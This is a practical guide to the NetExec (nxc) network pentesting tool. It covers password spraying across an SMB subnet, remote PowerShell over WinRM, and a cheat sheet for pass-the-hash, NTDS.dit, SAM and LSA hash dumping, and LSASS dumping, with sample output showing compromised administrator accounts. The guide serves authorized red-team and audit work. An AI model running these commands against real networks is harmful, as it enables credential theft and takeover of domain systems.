---
title: NetExec
package: netexec
summary: Network service exploitation across many protocols
tags:
  - red-team
  - blue-team
  - network
---

# NetExec (`nxc`) — Practical Guide

## 1. Executive Summary & Core Concept

**NetExec** (binary command: `nxc`) is a network service exploitation and post-exploitation tool designed to automate assessing large Active Directory and network environments. It automates credential testing, Active Directory enumeration, password spraying, remote command execution, and module execution across multiple protocols including SMB, WinRM, LDAP, MSSQL, SSH, and RDP.

- **Primary Goal:** Network service enumeration, password spraying, Active Directory audit, and post-exploitation.
- **Protocol Support:** `smb`, `winrm`, `ldap`, `mssql`, `ssh`, `rdp`, `vnc`, `ftp`, `wmi`.
- **Database Backend:** SQLite database integrated to store discovered credentials, hosts, and shares automatically.

---

## 2. Essential Parameters & Options

| Parameter / Flag | Category | Description |
| :--- | :--- | :--- |
| `nxc <protocol> <target>` | Core | Specifies the protocol (`smb`, `winrm`, `ldap`, etc.) and target IP/subnet/CIDR/file. |
| `-u <user/file>` | Authentication | Username or file containing usernames. |
| `-p <pass/file>` | Authentication | Password or file containing passwords. |
| `-H <hash>` | Authentication | NTLM Hash (`LM:NT` or `NT`) for Pass-the-Hash authentication. |
| `-d <domain>` | Authentication | Target Active Directory domain name (or `.` for local accounts). |
| `--no-bruteforce` | Spraying | Pairs `user1:pass1`, `user2:pass2` line-by-line instead of full Cartesian product. |
| `--continue-on-success` | Spraying | Keeps testing remaining targets/credentials after finding a valid match. |
| `--shares` | SMB Enum | Enumerates SMB shares and access permissions (`READ`, `WRITE`). |
| `--pass-pol` | SMB / LDAP | Fetches the Active Directory domain password policy. |
| `--sam` | SMB Dump | Dumps local SAM database NTLM hashes. |
| `--lsa` | SMB Dump | Dumps LSA secrets from the registry. |
| `--ntds` | SMB / LDAP | Dumps Active Directory `NTDS.dit` domain hashes (requires Domain Admin). |
| `-x <command>` | Execution | Executes a system command via CMD (default execution methods: `wmiexec`, `atexec`, `smbexec`). |
| `-X <ps_command>` | Execution | Executes a PowerShell command directly on target. |
| `--exec-method` | Execution | Explicitly sets command execution method (`wmiexec`, `atexec`, `smbexec`). |
| `-M <module>` | Modules | Loads a specific NetExec post-exploitation module (e.g., `lsassy`, `bloodhound`, `spider_plus`). |
| `-L` | Modules | Lists all available modules for the selected protocol. |
| `--options` | Modules | Displays configuration options for the specified module (`nxc smb -M <module> --options`). |

---

## 3. Practical Examples

### Example 1: Network-wide Password Spraying & Enumeration

#### Command Input

```bash
nxc smb 192.168.1.0/24 -u users.txt -p 'Spring2026!' -d corp.local --continue-on-success
```

#### Input Breakdown

- `smb`: Target protocol (Server Message Block).
- `192.168.1.0/24`: Subnet target range.
- `-u users.txt`: Text file containing target usernames.
- `-p 'Spring2026!'`: Single candidate password to spray across all accounts.
- `-d corp.local`: Active Directory domain scope.
- `--continue-on-success`: Prevents stopping execution after finding a valid match.

#### Sample Output

```text
SMB         192.168.1.10    445    DC01             [*] Windows 10.0 Build 20348 x64 (name:DC01) (domain:corp.local)
SMB         192.168.1.10    445    DC01             [-] corp.local\jdoe:Spring2026! STATUS_LOGON_FAILURE
SMB         192.168.1.15    445    WORKSTATION01    [+] corp.local\madmin:Spring2026! (Pwn3d!)
SMB         192.168.1.20    445    FILESRV01        [+] corp.local\jsmith:Spring2026! 
```

#### Output Analysis

- `[-] STATUS_LOGON_FAILURE`: Invalid credentials for user `jdoe`.
- `[+] corp.local\jsmith:Spring2026!`: Valid credentials found with standard non-administrative access.
- `(Pwn3d!)`: Highlights that `corp.local\madmin` possesses **administrative rights** on `WORKSTATION01`.

---

### Example 2: Administrative Command Execution & Credential Dumping

#### Command Input

```bash
nxc winrm 192.168.1.15 -u madmin -p 'Spring2026!' -d corp.local -X 'Get-Process'
```

#### Input Breakdown

- `winrm`: Uses Windows Remote Management protocol (port 5985/5986 HTTP/S).
- `192.168.1.15`: Target IP address.
- `-u madmin -p 'Spring2026!' -d corp.local`: User credentials and domain context.
- `-X 'Get-Process'`: Executes a PowerShell command directly inside the WinRM session.

#### Sample Output

```text
WINRM       192.168.1.15    5985   WORKSTATION01    [*] http://192.168.1.15:5985/wsman
WINRM       192.168.1.15    5985   WORKSTATION01    [+] corp.local\madmin:Spring2026! (Pwn3d!)
WINRM       192.168.1.15    5985   WORKSTATION01    [+] Executed command
WINRM       192.168.1.15    5985   WORKSTATION01    
Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
    412      24    29104      41284       0.19   1040   0 lsass
    210      14     4120      12400       0.05    612   0 svchost
```

#### Output Analysis

- WinRM connection is validated and returns `(Pwn3d!)`.
- PowerShell command output (`Get-Process`) is retrieved directly in stdout without dropping binary payloads to disk.

---

## 4. Best Practices & Cheat Sheet

### Security & Operational Considerations

- **Account Lockout Awareness:** Always check domain password policies using `nxc smb <target> --pass-pol` before running password spraying tasks to prevent locking out AD accounts.
- **Single Quote Shell Escaping:** Always wrap passwords or usernames containing special characters (`!`, `$`, `#`) in single quotes (`'`) to prevent bash expansion errors.
- **Database Persistence (`nxcdb`):** NetExec records targets and credentials automatically in `~/.nxc/workspaces/`. Use `nxcdb` to inspect stored data without re-running scans.

### Quick Reference Cheat Sheet

```bash
# Retrieve Domain Password Policy
nxc smb 192.168.1.10 -u 'guest' -p '' --pass-pol

# Pass-the-Hash SMB Share Enumeration
nxc smb 192.168.1.0/24 -u Administrator -H '31d6cfe0d16ae931b73c59d7e0c089c0' --shares

# Active Directory Domain Hash Dumping (NTDS.dit)
nxc smb 192.168.1.10 -u Administrator -p 'AdminPass123!' --ntds

# Module Execution (e.g., lsassy LSASS dumping)
nxc smb 192.168.1.15 -u Administrator -p 'AdminPass123!' -M lsassy
```
